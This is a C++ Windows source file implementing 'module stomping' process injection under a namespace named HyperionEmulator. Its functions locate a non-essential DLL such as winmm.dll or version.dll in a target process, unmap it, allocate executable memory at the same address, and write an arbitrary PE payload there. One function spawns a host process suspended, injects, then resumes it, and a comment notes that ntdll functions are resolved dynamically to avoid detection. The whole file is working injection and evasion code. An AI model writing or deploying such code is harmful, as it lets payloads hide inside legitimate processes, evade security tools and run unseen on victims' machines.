#define WIN32_LEAN_AND_MEAN
#include <Windows.h>
#include <TlHelp32.h>
#include <Psapi.h>
#include <winternl.h>
#include <algorithm>
#include <cstring>
#include "ModuleStomp.hpp"

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")

// Undocumented ntdll exports (dynamic load avoids import-by-name detection).
typedef NTSTATUS(NTAPI* pfn_NtCreateSection)(
    PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
typedef NTSTATUS(NTAPI* pfn_NtMapViewOfSection)(
    HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
typedef NTSTATUS(NTAPI* pfn_NtUnmapViewOfSection)(HANDLE, PVOID);

static pfn_NtCreateSection      g_NtCreateSection      = nullptr;
static pfn_NtMapViewOfSection   g_NtMapViewOfSection   = nullptr;
static pfn_NtUnmapViewOfSection g_NtUnmapViewOfSection = nullptr;

static bool LoadNtdllFuncs() {
    if (g_NtCreateSection) return true;
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (!nt) return false;
    g_NtCreateSection      = reinterpret_cast<pfn_NtCreateSection>(
        GetProcAddress(nt, "NtCreateSection"));
    g_NtMapViewOfSection   = reinterpret_cast<pfn_NtMapViewOfSection>(
        GetProcAddress(nt, "NtMapViewOfSection"));
    g_NtUnmapViewOfSection = reinterpret_cast<pfn_NtUnmapViewOfSection>(
        GetProcAddress(nt, "NtUnmapViewOfSection"));
    return g_NtCreateSection && g_NtMapViewOfSection && g_NtUnmapViewOfSection;
}

namespace HyperionEmulator {
namespace ModuleStomp {

void* FindRemoteModuleBase(HANDLE process, const wchar_t* moduleName) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32,
                                           GetProcessId(process));
    if (snap == INVALID_HANDLE_VALUE) return nullptr;

    MODULEENTRY32W me{};
    me.dwSize = sizeof(me);
    void* result = nullptr;
    if (Module32FirstW(snap, &me)) {
        do {
            if (_wcsicmp(me.szModule, moduleName) == 0) {
                result = me.modBaseAddr;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return result;
}

std::wstring FindVictimDll(HANDLE process, size_t minSize) {
    // Candidates ordered by preference (non-essential, usually loaded).
    static const wchar_t* kCandidates[] = {
        L"winmm.dll", L"version.dll", L"mswsock.dll",
        L"wintrust.dll", L"cryptbase.dll", L"sspicli.dll",
        L"profapi.dll", L"wldp.dll", nullptr
    };

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32,
                                           GetProcessId(process));
    if (snap == INVALID_HANDLE_VALUE) return {};

    MODULEENTRY32W me{};
    me.dwSize = sizeof(me);

    std::wstring best;
    if (Module32FirstW(snap, &me)) {
        do {
            if (me.modBaseSize < static_cast<DWORD>(minSize)) continue;
            for (int i = 0; kCandidates[i]; ++i) {
                if (_wcsicmp(me.szModule, kCandidates[i]) == 0) {
                    best = kCandidates[i];
                    goto found;
                }
            }
        } while (Module32NextW(snap, &me));
    }
found:
    CloseHandle(snap);
    return best;
}

StompResult StompIntoProcess(HANDLE targetProcess,
                              const std::wstring& victimDll,
                              const std::vector<uint8_t>& payload)
{
    StompResult res{};
    if (!LoadNtdllFuncs()) { res.lastError = ERROR_PROC_NOT_FOUND; return res; }
    if (payload.empty())   { res.lastError = ERROR_INVALID_DATA;   return res; }

    void* remoteBase = FindRemoteModuleBase(targetProcess, victimDll.c_str());
    if (!remoteBase) { res.lastError = ERROR_MOD_NOT_FOUND; return res; }

    // Unmap the victim from the target so we can re-map our payload over it.
    NTSTATUS st = g_NtUnmapViewOfSection(targetProcess, remoteBase);
    if (st < 0) { res.lastError = static_cast<DWORD>(st); return res; }

    // Allocate at that exact address in the target.
    SIZE_T payloadSize = payload.size();
    void* alloc = VirtualAllocEx(targetProcess, remoteBase,
                                 payloadSize, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_EXECUTE_READWRITE);
    if (!alloc) { res.lastError = GetLastError(); return res; }

    // Write the PE payload bytes.
    SIZE_T written = 0;
    if (!WriteProcessMemory(targetProcess, alloc,
                            payload.data(), payloadSize, &written)
        || written != payloadSize)
    {
        VirtualFreeEx(targetProcess, alloc, 0, MEM_RELEASE);
        res.lastError = GetLastError();
        return res;
    }

    res.targetProcess = targetProcess;
    res.remoteBase    = alloc;
    res.ok            = true;
    return res;
}

StompResult StompIntoCleanHost(const std::wstring& hostImagePath,
                                const std::wstring& victimDll,
                                const std::vector<uint8_t>& payload)
{
    StompResult res{};
    if (payload.empty()) { res.lastError = ERROR_INVALID_DATA; return res; }

    // Spawn the host process suspended.
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};

    // The image path must be mutable for CreateProcessW.
    std::wstring hostPath = hostImagePath;
    if (!CreateProcessW(hostPath.c_str(), nullptr, nullptr, nullptr,
                        FALSE, CREATE_SUSPENDED, nullptr, nullptr, &si, &pi))
    {
        res.lastError = GetLastError();
        return res;
    }

    // Wait a moment for the loader to map the initial image and DLLs.
    // We use NtResumeThread + a short wait then re-suspend is too racy;
    // instead do the stomp while still suspended (DLLs are mapped by the loader
    // before the entry point runs even in the suspended state on modern Windows).
    // Note: TLS callbacks fire before the entry point but after loader maps,
    // so the victim DLL should be present. If not, resume briefly then re-suspend.
    std::wstring victim = victimDll.empty()
        ? FindVictimDll(pi.hProcess, payload.size())
        : victimDll;

    if (victim.empty()) {
        // Victim not found — try after a brief resume so DLLs can init-load.
        ResumeThread(pi.hThread);
        Sleep(300);
        SuspendThread(pi.hThread);
        victim = FindVictimDll(pi.hProcess, payload.size());
    }

    if (victim.empty()) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        res.lastError = ERROR_MOD_NOT_FOUND;
        return res;
    }

    res = StompIntoProcess(pi.hProcess, victim, payload);
    if (!res.ok) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return res;
    }

    res.targetProcess = pi.hProcess;
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread);
    return res;
}

} // namespace ModuleStomp
} // namespace HyperionEmulator
